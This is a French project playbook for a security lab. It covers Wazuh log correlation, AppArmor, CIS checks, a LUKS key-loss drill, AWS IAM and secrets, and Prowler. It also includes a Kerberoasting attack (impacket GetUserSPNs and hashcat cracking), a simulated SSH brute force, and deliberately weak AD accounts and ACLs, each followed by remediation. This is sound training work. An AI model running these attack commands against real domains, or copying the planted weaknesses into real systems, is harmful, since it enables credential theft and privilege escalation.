---
titre: Challenges (toutes parties)
jalons: J2 à J7
exigences: P1-C1, P1-C2, P2-C1, P2-C2, P3-C1, P3-C2, P5-C1, P5-C2, P5-C3, P6-C1, P6-C2, P4-C1
tags: [zals, playbook, challenges]
---

# Challenges

> [!danger] ⛔ NE PAS COMMENCER AVANT
> **Tous** les socles (P0 à P6) sont validés et leurs checklists signées. Un challenge réussi ne rattrape jamais un socle manquant (CdC §13 : partie sans socle = 0).

## Ordre de réalisation

| # | Challenge | Exigence | Responsable | Relecteur | Dépend de |
|---|---|---|---|---|---|
| C1 | Centralisation des journaux + corrélation | P1-C1 | Louki | Zakaria | P1, P2 |
| C2 | 3 politiques Zero Trust | P1-C2 | Anouar | Louki | P1 |
| C3 | AppArmor en enforce sur le web | P2-C1 | Zakaria | Louki | P2 |
| C4 | 20 contrôles CIS Level 1 | P2-C2 | Zakaria (pilotage) + chacun ses VM | Anouar | P2, C1 (SCA Wazuh) |
| C5 | Masquage des données clients | P3-C1 | Zakaria | Soufiane | P3 |
| C6 | Simulation de perte de la clé LUKS | P3-C2 | Zakaria | Louki | P3 |
| C7 | Kerberoasting puis remédiation | P5-C1 | Soufiane (attaque : Anouar) | Anouar | P5 |
| C8 | BloodHound avant / après | P5-C2 | Soufiane | Louki | P5 |
| C9 | IAM cloud en moindre privilège | P5-C3 | Anouar | Soufiane | P6 |
| C10 | Secrets externalisés | P6-C1 | Zakaria (web) + Anouar (cloud) | Louki | P3, C9 |
| C11 | Prowler avant / après | P6-C2 | Anouar | Zakaria | C9, C10 |
| **C12** | **Volatility 3 (en dernier)** | **P4-C1** | **Anouar** | **Soufiane** | tous les autres |

---

## C1 — Centralisation des journaux et corrélation (P1-C1)

### 1. Installer Wazuh tout-en-un sur atl-siem

```bash
# [atl-siem-{{GRPnn}}] root — 4 Go de RAM, 50 Go de disque
curl -sO https://packages.wazuh.com/4.x/wazuh-install.sh       # ⚠ vérifier la version courante sur documentation.wazuh.com
bash wazuh-install.sh -a
#   → à la fin : identifiants admin du dashboard → <VAULT:wazuh/admin> (puis effacer le fichier wazuh-install-files.tar)
```

Limiter la mémoire de l'indexeur (VM de 4 Go) :

```bash
sed -i 's/^-Xms.*/-Xms1g/; s/^-Xmx.*/-Xmx1g/' /etc/wazuh-indexer/jvm.options
systemctl restart wazuh-indexer wazuh-manager wazuh-dashboard
free -h ; systemctl --no-pager status wazuh-indexer wazuh-manager wazuh-dashboard | grep Active
```

Dashboard : `https://10.100.0.3` depuis atl-admin (flux F05). Optionnel : remplacer le certificat du dashboard par `atl-siem` émis par la PKI.

### 2. Recevoir les journaux d'OPNsense

`/var/ossec/etc/ossec.conf`, ajouter dans `<ossec_config>` :

```xml
<remote>
  <connection>syslog</connection>
  <port>514</port>
  <protocol>tcp</protocol>
  <allowed-ips>10.100.0.2</allowed-ips>
  <local_ip>10.100.0.3</local_ip>
</remote>
```

```bash
systemctl restart wazuh-manager && ss -tlnp | egrep "514|1514|1515"
```

OPNsense : `System → Settings → Logging → Remote → +` : transport TCP(4), application(s) : `filter`, `suricata` (et `audit`), niveau info, hôte `10.100.0.3`, port 514.

### 3. Installer les agents

Règle temporaire (F07) : port 1515 ouvert sur WG_PROD / WG_DMZ pour l'enrôlement, **fermée** ensuite.

```bash
# [atl-web], [atl-db], [atl-admin] root
curl -s https://packages.wazuh.com/key/GPG-KEY-WAZUH | gpg --dearmor -o /usr/share/keyrings/wazuh.gpg
echo "deb [signed-by=/usr/share/keyrings/wazuh.gpg] https://packages.wazuh.com/4.x/apt/ stable main" > /etc/apt/sources.list.d/wazuh.list
apt update
WAZUH_MANAGER="10.100.0.3" WAZUH_AGENT_NAME="$(hostname)" apt install -y wazuh-agent
systemctl enable --now wazuh-agent
```

Sur atl-db, ajouter la collecte des journaux PostgreSQL dans `/var/ossec/etc/ossec.conf` de l'agent :

```xml
<localfile>
  <log_format>syslog</log_format>
  <location>/var/log/postgresql/postgresql-16-main.log</location>
</localfile>
```

```powershell
# [atl-dc] — MSI agent Windows téléchargé depuis documentation.wazuh.com
msiexec.exe /i wazuh-agent.msi /q WAZUH_MANAGER="10.100.0.3" WAZUH_AGENT_NAME="atl-dc-{{GRPnn}}"
NET START WazuhSvc
```

Vérification : `/var/ossec/bin/agent_control -l` sur atl-siem → tous les agents `Active`. Fermer le port 1515 (OPNsense + nftables du siem).

### 4. Horodatage NTP

Toutes les VM synchronisent leur heure sur OPNsense (P1 §5.1). Vérifier sur chaque VM : `timedatectl` (`System clock synchronized: yes`) ; sur le DC : `w32tm /query /status`.

### 5. Règle de corrélation : 5 échecs SSH puis un succès depuis la même IP

`/var/ossec/etc/rules/local_rules.xml` :

```xml
<group name="local,sshd,zals,correlation,">
  <!-- ZALS-C1 : succès d'authentification SSH précédé d'au moins 5 échecs depuis la même adresse en 5 minutes -->
  <rule id="100200" level="12" frequency="5" timeframe="300">
    <if_matched_group>authentication_failed</if_matched_group>
    <if_sid>5715</if_sid>
    <same_srcip />
    <description>ZALS-C1 : connexion SSH réussie après 5 échecs depuis $(srcip)</description>
    <mitre>
      <id>T1110</id>
    </mitre>
  </rule>
</group>
```

**Explication** : la règle se déclenche sur un succès SSH (5715 « sshd: authentication success ») lorsqu'au moins 5 événements du groupe `authentication_failed` ont été vus depuis la même adresse dans les 300 secondes. ⚠ À VALIDER avec `wazuh-logtest` (la sémantique de `frequency` avec `if_matched_group` dépend de la version).

```bash
/var/ossec/bin/wazuh-analysisd -t && systemctl restart wazuh-manager
/var/ossec/bin/wazuh-logtest       # coller 5 lignes "Invalid user" puis une ligne "Accepted publickey" de /var/log/auth.log
```

### 6. Test réel

L'authentification par mot de passe étant désactivée, les échecs sont générés avec des **utilisateurs inexistants** (journalisés `Invalid user`, groupe `authentication_failed`), puis un succès par clé, depuis la même source (atl-admin, seule autorisée en SSH : on simule un attaquant ayant pris la main sur le poste d'administration).

```bash
# [atl-admin-{{GRPnn}}] en tant que zakaria.{{nom}}
for u in admin root test oracle postgres; do ssh -o BatchMode=yes -o ConnectTimeout=5 $u@10.100.0.66 true; done
ssh zakaria.{{nom}}@10.100.0.66 hostname
```

Dashboard Wazuh → `Threat Hunting` (ou `Security events`) → filtre `rule.id:100200` : l'alerte apparaît avec `srcip 10.100.0.4`.

> [!example] 📸 CAPTURE `P1-C1-01` — Agents connectés
> **Quoi :** liste des agents `Active` (dashboard ou `agent_control -l`) + `ss -tlnp` du manager.
> **Fichier :** `evidence/P1/P1-C1-01_atl-siem-{{GRPnn}}_AAAAMMJJ_louki.png`

> [!example] 📸 CAPTURE `P1-C1-02` — Journaux multi-sources
> **Quoi :** dashboard avec des événements des sources : dc, web, db, OPNsense (filter) et Suricata.
> **Fichier :** `evidence/P1/P1-C1-02_atl-siem-{{GRPnn}}_AAAAMMJJ_louki.png`

> [!example] 📸 CAPTURE `P1-C1-03` — Alerte de corrélation (preuve exigée)
> **Quoi :** le terminal de atl-admin (5 échecs + 1 succès) et l'alerte 100200 dans Wazuh, mêmes horodatages.
> **Fichier :** `evidence/P1/P1-C1-03_atl-siem-{{GRPnn}}_AAAAMMJJ_louki.png`

> [!success] 💾 COMMIT
> **Branche :** `feat/louki/p1-c1-siem` · **Fichiers :** `siem/wazuh/local_rules.xml`, `siem/wazuh/ossec-remote.xml`, `siem/wazuh/agent-localfile-db.xml`, `siem/wazuh/README.md` (installation, sources, test), preuves · **Message :** `feat(p1-c1): Wazuh, collecte de toutes les VM et regle de correlation 100200`

---

## C2 — Trois politiques Zero Trust (P1-C2)

Les trois politiques sont rédigées dans [Dossier-architecture — §27. Politiques Zero Trust (challenge P1-C2)](../01-Architecture/Dossier-architecture.md). Ce challenge consiste à les **relier à leur mise en œuvre et à leur preuve** :

| Politique | Mise en œuvre technique | Preuve existante |
|---|---|---|
| ZT-1 Administration des serveurs | `AllowGroups`, clés, règles F02 (source .4), nftables, TOTP (bonus) | `P2-S2-02`, `P1-S5-03`, `P1-C1-03` |
| ZT-2 Application → base | `pg_hba` .66/32 + `scram-sha-256` + `hostssl`, nftables db, règle F11, GRANT sans DDL | `P3-S2-01`, `P1-S5-02` |
| ZT-3 Archives cloud | politique de bucket (TLS, compte), utilisateur `svc-backup` limité, MFA humains, CloudTrail | `P6-S1-01`, `P6-S3-02`, `P5-C3-01` |

> [!success] 💾 COMMIT
> **Message :** `docs(p1-c2): politiques Zero Trust reliees aux controles et aux preuves`

---

## C3 — AppArmor en mode enforce sur le serveur web (P2-C1)

```bash
# [atl-web-{{GRPnn}}] root
apt install -y apparmor-utils
aa-status | head -5
```

Profil `/etc/apparmor.d/usr.sbin.nginx` :

```text
#include <tunables/global>

/usr/sbin/nginx flags=(attach_disconnected) {
  #include <abstractions/base>
  #include <abstractions/nameservice>
  #include <abstractions/openssl>

  capability dac_override,
  capability dac_read_search,
  capability net_bind_service,
  capability setgid,
  capability setuid,

  network inet stream,
  network inet dgram,
  network unix stream,

  /usr/sbin/nginx                 mr,
  /etc/nginx/**                    r,
  /etc/ssl/openssl.cnf             r,
  /etc/ssl/certs/**                r,
  /etc/nginx/tls/**                r,
  /usr/share/nginx/**              r,
  /var/www/**                      r,
  /var/log/nginx/*                 w,
  /var/lib/nginx/**               rw,
  /run/nginx.pid                  rw,
  /proc/sys/kernel/random/boot_id  r,

  # Interdictions explicites (journalisées)
  deny /etc/shadow                 r,
  deny /opt/atlasapp/**            rw,
  deny /home/**                    rw,
  deny /root/**                    rw,
}
```

```bash
apparmor_parser -r /etc/apparmor.d/usr.sbin.nginx
aa-complain /usr/sbin/nginx           # 1. mode apprentissage
systemctl restart nginx
# 2. utiliser le site normalement (connexion, liste des clients) depuis atl-cli pendant quelques minutes
aa-logprof                            # 3. ajouter les accès légitimes manquants proposés, refuser le reste
aa-enforce /usr/sbin/nginx            # 4. mode enforce
systemctl restart nginx && aa-status | grep -A2 nginx
```

**Test de blocage** : faire servir par nginx un fichier interdit.

```bash
# [atl-web] root — configuration de test TEMPORAIRE
echo "secret de test" > /opt/atlasapp/secret-test.txt
cat > /etc/nginx/sites-enabled/zz-test-apparmor.conf <<'EOF'
server { listen 127.0.0.1:8099; location / { alias /opt/atlasapp/; } }
EOF
nginx -t && systemctl reload nginx
curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:8099/secret-test.txt     # attendu : 403
journalctl -k --since "2 min ago" | grep 'apparmor="DENIED"' | grep nginx         # attendu : DENIED … /opt/atlasapp/secret-test.txt
rm /etc/nginx/sites-enabled/zz-test-apparmor.conf /opt/atlasapp/secret-test.txt && systemctl reload nginx
```

> [!example] 📸 CAPTURE `P2-C1-01` — aa-status
> **Quoi :** `aa-status` montrant `/usr/sbin/nginx` en enforce.
> **Fichier :** `evidence/P2/P2-C1-01_atl-web-{{GRPnn}}_AAAAMMJJ_zakaria.png`

> [!example] 📸 CAPTURE `P2-C1-02` — Blocage journalisé (preuve exigée)
> **Quoi :** le code 403 et la ligne `apparmor="DENIED"` (opération, fichier, profil).
> **Fichier :** `evidence/P2/P2-C1-02_atl-web-{{GRPnn}}_AAAAMMJJ_zakaria.png`

> [!success] 💾 COMMIT
> **Branche :** `feat/zakaria/p2-c1-apparmor` · **Fichiers :** `systems/apparmor/usr.sbin.nginx`, `systems/apparmor/README.md` · **Message :** `feat(p2-c1): profil AppArmor nginx en enforce et test de blocage`

---

## C4 — 20 contrôles CIS Level 1 (P2-C2)

Référentiel : **CIS Ubuntu Linux 24.04 LTS Benchmark** (téléchargement gratuit sur cisecurity.org). ⚠ Les numéros ci-dessous sont indicatifs : reporter le numéro exact de la version du benchmark utilisée. Le module SCA de Wazuh (`Configuration Assessment`) aide à vérifier automatiquement.

Fichier `systems/cis/conformite.md` : une ligne par contrôle **et par VM** (web, db, siem, admin, cli…).

| # | Contrôle (CIS L1) | Commande de vérification | Attendu |
|---|---|---|---|
| 1 | Module `cramfs` désactivé | `modprobe -n -v cramfs` | `install /bin/false` |
| 2 | Module `usb-storage` désactivé | `modprobe -n -v usb-storage` | `install /bin/false` (N/A justifié sur rca/ica) |
| 3 | `/tmp` monté avec `nodev,nosuid,noexec` | `findmnt -n /tmp` | options présentes |
| 4 | AppArmor activé au démarrage | `grep -c apparmor=1 /proc/cmdline ; aa-enabled` | `Yes` |
| 5 | Profils AppArmor en enforce ou complain | `aa-status --profiled ; aa-status --complaining` | aucun profil non confiné inattendu |
| 6 | Core dumps restreints | `sysctl fs.suid_dumpable ; grep "hard core" /etc/security/limits.d/*` | `0` |
| 7 | ASLR actif | `sysctl kernel.randomize_va_space` | `2` |
| 8 | Synchronisation de l'heure configurée | `chronyc sources` | serveur OPNsense `^*` |
| 9 | `avahi-daemon` absent | `dpkg -s avahi-daemon` | non installé |
| 10 | `cups` absent | `dpkg -s cups` | non installé |
| 11 | Routage IP désactivé | `sysctl net.ipv4.ip_forward` | `0` (N/A sur k3s) |
| 12 | Redirections ICMP refusées | `sysctl net.ipv4.conf.all.accept_redirects` | `0` |
| 13 | Routage par la source refusé | `sysctl net.ipv4.conf.all.accept_source_route` | `0` |
| 14 | Paquets « martiens » journalisés | `sysctl net.ipv4.conf.all.log_martians` | `1` |
| 15 | SYN cookies actifs | `sysctl net.ipv4.tcp_syncookies` | `1` |
| 16 | Pare-feu avec politique par défaut « drop » | `nft list chain inet filter input` | `policy drop` |
| 17 | auditd installé et actif | `systemctl is-enabled auditd ; auditctl -l \| wc -l` | `enabled`, règles > 0 |
| 18 | sudo utilise un pseudo-terminal | `grep -r use_pty /etc/sudoers.d/` | présent |
| 19 | Fichier journal sudo configuré | `grep -r logfile /etc/sudoers.d/` | présent |
| 20 | SSH : `PermitRootLogin no` | `sshd -T \| grep permitrootlogin` | `no` |
| 21 | SSH : `MaxAuthTries` ≤ 4 | `sshd -T \| grep maxauthtries` | `3` |
| 22 | SSH : bannière configurée | `sshd -T \| grep banner` | `/etc/issue.net` |
| 23 | Âge maximal du mot de passe ≤ 365 j | `grep ^PASS_MAX_DAYS /etc/login.defs` | `90` |
| 24 | Droits de `/etc/shadow` | `stat -c "%a %U %G" /etc/shadow` | `640 root shadow` |

Format du tableau de conformité :

```markdown
| Contrôle | VM | Statut | Preuve |
|---|---|---|---|
| 1.1.1.1 cramfs | atl-web | Conforme | evidence/P2/P2-C2-web.txt l.12 |
| 1.1.1.x usb-storage | atl-ica | Non applicable (justifié : clé USB de transfert PKI) | — |
| 3.3.x ip_forward | atl-k3s | Non applicable (nœud Kubernetes) | — |
```

Script de collecte (`systems/cis/check.sh`) : exécuter toutes les commandes de vérification et rediriger vers `evidence/P2/P2-C2_<vm>_AAAAMMJJ.txt`.

> [!example] 📸 CAPTURE `P2-C2-01` — Résultats SCA Wazuh
> **Quoi :** page `Configuration Assessment` de chaque agent Linux (pourcentage de conformité CIS).
> **Fichier :** `evidence/P2/P2-C2-01_atl-siem-{{GRPnn}}_AAAAMMJJ_zakaria.png`

> [!success] 💾 COMMIT
> **Message :** `docs(p2-c2): 24 controles CIS L1 verifies par VM (conforme/corrige/N/A)`

---

## C5 — Masquage des données clients (P3-C1)

Le masquage est déjà codé (`mask()` dans `app.py`). Démonstration avant / après :

```bash
# [atl-web] root — AVANT : masquage désactivé (temporaire, pour la capture)
sed -i 's/^MASKING=.*//' /etc/atlasapp/env && echo "MASKING=off" >> /etc/atlasapp/env && systemctl restart atlasapp
#   → capture de la page /clients depuis atl-cli : numéros complets (TEST-…)
# APRÈS : masquage activé (valeur définitive)
sed -i 's/^MASKING=.*/MASKING=on/' /etc/atlasapp/env && systemctl restart atlasapp
#   → capture : seuls les 4 derniers caractères sont visibles
```

Vérifier aussi qu'aucune réponse ne contient la valeur complète : `curl -s -b cookie.txt https://www…/clients | grep -c "TEST-4970"` → `0` après masquage.

> [!example] 📸 CAPTURE `P3-C1-01` et `P3-C1-02` — Avant / après
> **Fichier :** `evidence/P3/P3-C1-0<1|2>_atl-cli-{{GRPnn}}_AAAAMMJJ_zakaria.png`

---

## C6 — Simulation de perte de la clé LUKS (P3-C2)

> [!warning] Pré-requis absolu
> Clé de secours **et** sauvegarde de l'en-tête LUKS vérifiées dans le coffre. Sauvegarde restic récente (`restic snapshots`).

```bash
# [atl-db] root — 1. constat initial
cryptsetup luksDump /dev/sdb | grep -E "^  [0-9]: luks2"        # slots 0 (principale) et 1 (secours)
# 2. Incident simulé : la phrase principale est « perdue » → on détruit le slot 0
cryptsetup luksKillSlot /dev/sdb 0          # authentification demandée : saisir la CLÉ DE SECOURS
cryptsetup luksDump /dev/sdb | grep -E "^  [0-9]: luks2"        # il ne reste que le slot 1
# 3. Redémarrage : la phrase principale ne fonctionne plus
reboot
#    console : saisir l'ancienne phrase → refus ; saisir la clé de secours → volume ouvert, PostgreSQL démarre
# 4. Reprise : nouvelle phrase principale
cryptsetup luksAddKey /dev/sdb              # authentification : clé de secours ; nouvelle phrase → <VAULT:luks/db-principale-v2>
cryptsetup luksDump /dev/sdb | grep -E "^  [0-9]: luks2"
# 5. Contrôle des données
sudo -u postgres psql atlasapp -c "SELECT count(*) FROM customer;"
```

Compte rendu `data/luks/exercice-perte-cle.md` : date, participants, chronologie, durée d'indisponibilité, ce qui a fonctionné, améliorations (ex. tester aussi la restauration de l'en-tête avec `luksHeaderRestore` sur un disque de test).

> [!example] 📸 CAPTURE `P3-C2-01` à `P3-C2-03`
> **Quoi :** slots avant/après destruction, console de démarrage (refus puis succès avec la clé de secours), nouvelle clé ajoutée et données intactes.
> **Fichier :** `evidence/P3/P3-C2-0<n>_atl-db-{{GRPnn}}_AAAAMMJJ_zakaria.png`

---

## C7 — Kerberoasting puis remédiation (P5-C1)

> [!important] Périmètre
> Attaque menée uniquement contre `{{grpnn}}.atlaslog.local`, depuis `atl-admin` (seule machine autorisée à joindre le DC sur 88/389, flux F04).

### 1. Compte de service volontairement faible (Soufiane)

```powershell
# [atl-dc] — mot de passe faible mais conforme à la GPO (12 caractères, complexité)
New-ADUser -Name "svc-sql" -SamAccountName "svc-sql" -Path "OU=Comptes-Service,OU=ZALS,DC={{grpnn}},DC=atlaslog,DC=local" `
  -AccountPassword (ConvertTo-SecureString "Atlaslog2026!" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true
setspn -S MSSQLSvc/atl-db-{{GRPnn}}.{{grpnn}}.atlaslog.local:1433 {{GRPnn}}\svc-sql
setspn -L {{GRPnn}}\svc-sql
```

### 2. Attaque (Anouar, depuis atl-admin)

```bash
# [atl-admin-{{GRPnn}}] en tant que anouar.{{nom}}
sudo apt install -y pipx hashcat pocl-opencl-icd && pipx install impacket && pipx ensurepath
# liste de mots de passe « faibles » courants de l'entreprise (simulée)
printf "Atlaslog2025!\nAtlaslog2026!\nPrintemps2026!\nBienvenue123!\n" > ~/wordlist-zals.txt
GetUserSPNs.py {{grpnn}}.atlaslog.local/anouar.{{nom}} -dc-ip 10.100.0.34 -request -outputfile ~/kerberoast.hash
#   (mot de passe du compte quotidien d'Anouar : un simple utilisateur du domaine suffit)
head -c 120 ~/kerberoast.hash ; echo
grep -o '^\$krb5tgs\$[0-9]*' ~/kerberoast.hash      # 23 = RC4 (mode hashcat 13100), 18 = AES256 (mode 19700)
hashcat -m 13100 -a 0 ~/kerberoast.hash ~/wordlist-zals.txt --force
hashcat -m 13100 --show ~/kerberoast.hash          # attendu : …:Atlaslog2026!
```

⚠ Si `GetUserSPNs.py` échoue avec `strongerAuthRequired` (signature LDAP exigée en P5-S3) : ajouter `-k` après avoir obtenu un ticket (`getTGT.py`), ou l'option LDAPS de votre version d'impacket. Le paquet `john` d'Ubuntu ne gère pas ce format : on utilise `hashcat` (mode 13100 pour RC4, 19700 pour AES256).

### 3. Remédiation (Soufiane)

Option retenue : **mot de passe aléatoire de 30 caractères + AES uniquement** (l'option gMSA est décrite dans le rapport comme alternative).

```powershell
# [atl-dc]
Add-Type -AssemblyName System.Web
$pwd = [System.Web.Security.Membership]::GeneratePassword(30, 6)      # → <VAULT:ad/svc-sql>
Set-ADAccountPassword svc-sql -Reset -NewPassword (ConvertTo-SecureString $pwd -AsPlainText -Force)
Set-ADUser svc-sql -KerberosEncryptionType AES128,AES256 -PasswordNeverExpires $false
Remove-Variable pwd
```

### 4. Rejouer l'attaque

```bash
# [atl-admin] — même procédure
GetUserSPNs.py {{grpnn}}.atlaslog.local/anouar.{{nom}} -dc-ip 10.100.0.34 -request -outputfile ~/kerberoast-apres.hash
hashcat -m 19700 -a 0 ~/kerberoast-apres.hash ~/wordlist-zals.txt --force     # ticket désormais AES256 ($krb5tgs$18$)
hashcat -m 19700 --show ~/kerberoast-apres.hash
#   attendu : Status « Exhausted », aucun mot de passe retrouvé
shred -u ~/kerberoast*.hash ~/wordlist-zals.txt
```

> [!example] 📸 CAPTURE `P5-C1-01` — Attaque réussie (preuve exigée)
> **Quoi :** `GetUserSPNs.py` (SPN trouvé, ticket obtenu ; hachage tronqué) et `hashcat --show` affichant le mot de passe (à flouter dans le rapport après la première capture).
> **Fichier :** `evidence/P5/P5-C1-01_atl-admin-{{GRPnn}}_AAAAMMJJ_anouar.png`

> [!example] 📸 CAPTURE `P5-C1-02` — Échec après remédiation (preuve exigée)
> **Quoi :** `Get-ADUser svc-sql -Properties KerberosEncryptionType,PasswordLastSet` + `hashcat` : statut « Exhausted », 0 mot de passe retrouvé.
> **Fichier :** `evidence/P5/P5-C1-02_atl-admin-{{GRPnn}}_AAAAMMJJ_anouar.png`

> [!success] 💾 COMMIT
> **Branche :** `test/soufiane/p5-c1-kerberoasting` · **Fichiers :** `identity/kerberoasting/README.md` (procédure, résultats, remédiation), captures · **Message :** `test(p5-c1): kerberoasting reussi puis bloque (mot de passe 30 car. + AES)`
> **Interdit :** fichiers de hachage, liste de mots de passe.

---

## C8 — BloodHound : chemins d'attaque avant / après (P5-C2)

### 1. Créer un chemin d'attaque réaliste (situation « avant »)

```powershell
# [atl-dc] — erreur de délégation volontaire, typique d'une PME
New-ADGroup -Name "GG-Helpdesk" -GroupScope Global -Path "OU=Groupes,OU=ZALS,DC={{grpnn}},DC=atlaslog,DC=local"
Add-ADGroupMember "GG-Helpdesk" -Members "zakaria.{{nom}}"
# le Helpdesk reçoit "Contrôle total" sur l'OU Tier0-Admins (donc sur adm.soufiane, membre de Domain Admins)
dsacls "OU=Tier0-Admins,OU=ZALS,DC={{grpnn}},DC=atlaslog,DC=local" /I:T /G "{{GRPnn}}\GG-Helpdesk:GA"
```

Chemin attendu : `zakaria.{{nom}}` → MemberOf `GG-Helpdesk` → GenericAll sur `adm.soufiane` → MemberOf `Domain Admins`.

### 2. Collecte

```powershell
# [atl-dc] — SharpHound (version CE) téléchargé depuis le dépôt officiel BloodHound ⚠
.\SharpHound.exe -c All --zipfilename avant-$(Get-Date -f yyyyMMdd).zip
```

### 3. Analyse (BloodHound CE)

BloodHound CE fonctionne avec Docker et demande ~4 Go de RAM : il est installé **sur le PC d'Anouar** (32 Go, ressource du groupe), hors ligne. Le fichier zip est transféré par clé USB (il contient la description du domaine fictif : à ne pas publier).

Requêtes à capturer : « Shortest paths to Domain Admins », « Find principals with DCSync rights », « Kerberoastable users ».

### 4. Remédiation et collecte « après »

```powershell
dsacls "OU=Tier0-Admins,OU=ZALS,DC={{grpnn}},DC=atlaslog,DC=local" /R "{{GRPnn}}\GG-Helpdesk"
Remove-ADGroupMember "GG-Helpdesk" -Members "zakaria.{{nom}}" -Confirm:$false
# Protéger l'OU Tier 0 : bloquer l'héritage des délégations
.\SharpHound.exe -c All --zipfilename apres-$(Get-Date -f yyyyMMdd).zip
```

**Critère** : plus aucun chemin d'un compte non-Tier 0 vers `Domain Admins` (hormis les administrateurs intégrés).

> [!example] 📸 CAPTURE `P5-C2-01` / `P5-C2-02` — Graphes avant / après (preuve exigée)
> **Fichier :** `evidence/P5/P5-C2-0<1|2>_PC-ANOUAR_AAAAMMJJ_soufiane.png`

---

## C9 — IAM cloud en moindre privilège (P5-C3)

| Exigence | Mise en œuvre | Preuve |
|---|---|---|
| Aucun accès root utilisé | root avec MFA, aucune clé ; rapport d'identification | `aws iam generate-credential-report` puis `get-credential-report` (colonne `password_last_used` du root ancienne, `access_key_1_active=false`) |
| MFA sur tous les comptes | utilisateurs nominatifs des 4 membres, MFA obligatoire, politique `DenyAllWithoutMFA` | colonne `mfa_active=true` pour chaque humain |
| Rôles en moindre privilège | `role-admin-{{grpnn}}` (administration, MFA), `role-audit-{{grpnn}}` (`SecurityAudit` + `ViewOnlyAccess`, pour Prowler), `svc-backup` limité à `restic/` | captures IAM |
| Aucune clé en dur dans le code ou le dépôt | gitleaks sur tout l'historique | sortie `gitleaks git` |

```bash
# [AWS CloudShell] — utilisateurs nominatifs (console seulement), dans des groupes
for u in soufiane louki zakaria; do aws iam create-user --user-name $u.{{nom}}; aws iam create-login-profile --user-name $u.{{nom}} --password-reset-required --password '<VAULT:aws/initial>' ; done
aws iam create-group --group-name grp-audit-$G
aws iam attach-group-policy --group-name grp-audit-$G --policy-arn arn:aws:iam::aws:policy/SecurityAudit
aws iam attach-group-policy --group-name grp-audit-$G --policy-arn arn:aws:iam::aws:policy/job-function/ViewOnlyAccess
aws iam put-group-policy --group-name grp-audit-$G --policy-name deny-without-mfa --policy-document file://deny-without-mfa.json
for u in soufiane louki zakaria; do aws iam add-user-to-group --group-name grp-audit-$G --user-name $u.{{nom}}; done
# politique de mots de passe du compte (contrôle Prowler/CIS)
aws iam update-account-password-policy --minimum-password-length 14 --require-symbols --require-numbers \
  --require-uppercase-characters --require-lowercase-characters --max-password-age 90 --password-reuse-prevention 12
aws iam generate-credential-report && sleep 5 && aws iam get-credential-report --query Content --output text | base64 -d | cut -d, -f1,4,5,8,9,11
```

Chaque membre active son MFA à la première connexion.

```bash
# [PC de chaque membre, dans le dépôt] — recherche de secrets sur TOUT l'historique
gitleaks git --log-opts="--all" --redact --no-banner -v | tee evidence/P5/P5-C3-02_gitleaks_AAAAMMJJ.txt
#   attendu : "no leaks found"
```

> [!example] 📸 CAPTURE `P5-C3-01` — IAM (preuve exigée)
> **Quoi :** rapport d'identification (root sans clé, MFA partout), groupes et politiques.
> **Fichier :** `evidence/P5/P5-C3-01_cloudshell_AAAAMMJJ_anouar.png`

> [!example] 📸 CAPTURE `P5-C3-02` — Recherche de secrets (preuve exigée)
> **Fichier :** `evidence/P5/P5-C3-02_gitleaks_AAAAMMJJ_anouar.png`

---

## C10 — Secrets externalisés (P6-C1)

Objectif : plus **aucun** secret dans le code, la configuration versionnée ou l'historique Git, et le secret est récupéré à l'exécution.

### Option retenue pour l'application : identifiants chiffrés de systemd (`systemd-creds`)

Le mot de passe de la base n'est plus dans `/etc/atlasapp/env` : il est chiffré avec une clé propre à la machine et n'est déchiffré que dans l'espace mémoire du service.

```bash
# [atl-web] root
read -rs DBPASS                                                     # coller <VAULT:db/svc-web>
printf '%s' "$DBPASS" | systemd-creds encrypt --name=db_password - /etc/atlasapp/db_password.cred
unset DBPASS ; chmod 600 /etc/atlasapp/db_password.cred
sed -i '/^DB_PASSWORD=/d' /etc/atlasapp/env
mkdir -p /etc/systemd/system/atlasapp.service.d
printf '[Service]\nLoadCredentialEncrypted=db_password:/etc/atlasapp/db_password.cred\n' > /etc/systemd/system/atlasapp.service.d/creds.conf
systemctl daemon-reload && systemctl restart atlasapp
```

Modification de `app.py` (fonction `db()`), version dépôt :

```python
def secret(name: str) -> str:
    """Lit un secret fourni par systemd (LoadCredentialEncrypted), jamais depuis le code."""
    path = os.path.join(os.environ["CREDENTIALS_DIRECTORY"], name)
    with open(path, encoding="utf-8") as f:
        return f.read().strip()

def db():
    return psycopg.connect(host=os.environ["DB_HOST"], dbname=os.environ["DB_NAME"],
                           user=os.environ["DB_USER"], password=secret("db_password"),
                           sslmode="verify-full", sslrootcert=os.environ.get("DB_SSLROOTCERT"))
```

**Démonstration de récupération** :

```bash
systemctl show atlasapp -p LoadCredentialEncrypted
grep -c DB_PASSWORD /etc/atlasapp/env                   # 0
strings /etc/atlasapp/db_password.cred | head -3        # contenu chiffré
curl -sk https://127.0.0.1:8443/ -H "Host: www.{{grpnn}}.atlaslog.local" | head -2   # l'application fonctionne
```

### Côté cloud (Anouar)

Le mot de passe restic et la clé `svc-backup` sont rangés dans **AWS Secrets Manager** (`atlaslog/{{grpnn}}/restic`) comme copie de référence pour la reprise après sinistre (récupérable uniquement par un humain avec MFA). ⚠ Coût : Secrets Manager est payant au-delà de la période d'essai ; alternative gratuite : **SSM Parameter Store**, type `SecureString`.

```bash
# [AWS CloudShell]
aws ssm put-parameter --name /atlaslog/$G/restic-password --type SecureString --value '<VAULT:backup/restic-password>'
aws ssm get-parameter --name /atlaslog/$G/restic-password --with-decryption --query Parameter.Value --output text | wc -c
```

Puis `gitleaks git --log-opts="--all" --redact --no-banner` sur le dépôt → aucun secret.

> [!example] 📸 CAPTURE `P6-C1-01` / `P6-C1-02` (preuves exigées)
> **Quoi :** récupération du secret (service fonctionnel, fichier chiffré, `env` sans mot de passe) ; paramètre SSM ; gitleaks sans fuite.
> **Fichier :** `evidence/P6/P6-C1-0<n>_<vm|cloudshell>_AAAAMMJJ_<prenom>.png`

---

## C11 — Prowler avant / après (P6-C2)

```bash
# [AWS CloudShell] connecté avec un compte du groupe grp-audit (lecture seule)
pip install --user prowler          # ⚠ ou pipx ; vérifier la commande sur docs.prowler.com
~/.local/bin/prowler aws --region eu-west-3 --output-formats html csv json-ocsf --output-directory ~/prowler-avant
ls ~/prowler-avant ; grep -c '"CRITICAL"\|"HIGH"' ~/prowler-avant/*.ocsf.json
# télécharger le rapport : Actions → Download file
```

Remédier **tous** les constats CRITICAL et HIGH, un par un, en notant dans `cloud/prowler/remediations.md` : ID du contrôle, ressource, mesure, commande. Exemples fréquents (à confirmer dans **votre** rapport) :

| Constat (exemple) | Remédiation |
